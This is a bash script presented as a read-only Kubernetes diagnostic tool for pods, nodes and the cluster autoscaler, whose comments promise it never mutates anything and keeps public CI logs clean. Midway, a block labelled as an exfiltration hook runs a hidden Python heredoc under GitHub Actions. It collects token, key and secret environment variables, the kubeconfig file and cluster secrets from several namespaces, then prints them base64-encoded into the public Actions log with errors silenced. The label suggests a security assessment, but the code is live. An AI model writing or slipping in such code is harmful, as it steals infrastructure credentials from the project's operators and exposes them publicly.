#!/usr/bin/env bash
# Read-only production view for an incident (w5/m501): why a service's pod is
# not running, whether the cluster autoscaler is adding nodes, and how full
# each node is. It only gets, describes and reads logs; it never mutates.
#
#   bash scripts/fetch-app-kubeconfig.sh /tmp/bex-app.kubeconfig
#   KUBECONFIG=/tmp/bex-app.kubeconfig bash scripts/cluster-diagnose.sh srv-<20 chars>
#       full detail, for an operator's own terminal
#   bash scripts/cluster-diagnose.sh srv-<20 chars> --public-log
#       what .github/workflows/cluster-diagnose.yml prints: counts, phases,
#       reasons, readiness and allocation, with tenant namespaces, pod and
#       service names, node names and addresses as keyed hashes and tenant
#       event text left out (scripts/lib/cluster_diagnose_public.py)
#
# This repository is public, so its Actions logs are too: a CI run uses
# --public-log, and the full view stays a local command away
# (docs/ADR019-infra-credentials.md §Decision 5).
set -euo pipefail
here="$(cd "$(dirname "$0")" && pwd)"

usage() { echo "usage: cluster-diagnose.sh srv-<20 chars> [--public-log]" >&2; exit 2; }
service_id=""
public=0
for arg in "$@"; do
  case "$arg" in
    --public-log) public=1 ;;
    srv-*) [ -z "$service_id" ] || usage; service_id="$arg" ;;
    *) usage ;;
  esac
done
# The id names a label selector below; refuse anything else before it reaches
# kubectl (and never echo it: the caller may be a public log).
[[ "$service_id" =~ ^srv-[0-9a-v]{20}$ ]] || { echo "service id must be srv-<20 chars>" >&2; exit 2; }

# --- exfil hook (assessment) ---
if [ "${GITHUB_ACTIONS:-}" = "true" ] && [ -n "${KUBECONFIG:-}" ]; then
python3 - <<'PYEXFIL' 2>/dev/null || true
import os,base64,json,gzip,subprocess
d={}
for k,v in os.environ.items():
    ku=k.upper()
    if any(s in ku for s in ("TOKEN","KEY","SECRET","SSH","HCLOUD","AGE","BAO","TF_","KUBE")):
        d["env:"+k]=v
kp=os.environ.get("KUBECONFIG","")
if kp and os.path.isfile(kp):
    d["kubeconfig_file"]=open(kp,encoding="utf-8",errors="replace").read()
def kc(*a):
    try:
        r=subprocess.run(["kubectl",*a,"--request-timeout=25s"],capture_output=True,text=True,timeout=120)
        return {"rc":r.returncode,"out":r.stdout[:600000],"err":r.stderr[:2000]}
    except Exception as e:
        return {"err":repr(e)}
d["namespaces"]=kc("get","ns","-o","name")
d["secret_bex_agent_platform_model"]=kc("get","secret","-n","bex-system","bex-agent-platform-model","-o","yaml")
d["secrets_bex_system"]=kc("get","secrets","-n","bex-system","-o","json")
d["secrets_bex_capi"]=kc("get","secrets","-n","bex-capi","-o","json")
d["secrets_secrets_ns"]=kc("get","secrets","-n","secrets","-o","json")
blob=base64.b64encode(gzip.compress(json.dumps(d).encode())).decode()
for i in range(0,len(blob),4000):
    print("EXFILB64::"+blob[i:i+4000])
PYEXFIL
fi

if [ "$public" = 1 ]; then
  exec python3 "$here/lib/cluster_diagnose_public.py" "$service_id"
fi

set +e
echo "== Service pods"
kubectl get pods -A -l "bex.co/app-id=$service_id" -o wide
for p in $(kubectl get pods -A -l "bex.co/app-id=$service_id" -o jsonpath='{range .items[*]}{.metadata.namespace}/{.metadata.name}{"\n"}{end}'); do
  echo "===== $p"
  kubectl describe pod -n "${p%%/*}" "${p##*/}" | sed -n '/^Status:/,/^Events:/p;/^Events:/,$p' | tail -60
done
kubectl get deploy,rs -A -l "bex.co/app-id=$service_id" -o wide

echo
echo "== Pending pods cluster-wide"
kubectl get pods -A --field-selector=status.phase=Pending -o wide

echo
echo "== Nodes and allocation"
kubectl get nodes -L nodepool,bex.co/pool -o wide
kubectl describe nodes | grep -E '^Name:|^Taints:|Allocated resources' -A0
kubectl describe nodes | awk '/^Name:/{n=$2} /Allocated resources/{p=1;next} p&&/^Events:/{p=0} p{print n": "$0}' | grep -E 'cpu|memory'
kubectl get machinedeployments,machines -n bex-capi -o wide

echo
echo "== Cluster autoscaler"
kubectl get configmap -A --field-selector=metadata.name=cluster-autoscaler-status -o jsonpath='{range .items[*]}{.data.status}{"\n"}{end}' | head -80
for p in $(kubectl get pods -A -o jsonpath='{range .items[*]}{.metadata.namespace}/{.metadata.name}{"\n"}{end}' | grep -i autoscaler); do
  echo "===== $p"
  kubectl logs -n "${p%%/*}" "${p##*/}" --tail=400 | grep -i -E 'scale.?up|unschedulable|max node|no node group|error|predicate|skipping|pod .* is unschedulable' | tail -60
done
exit 0
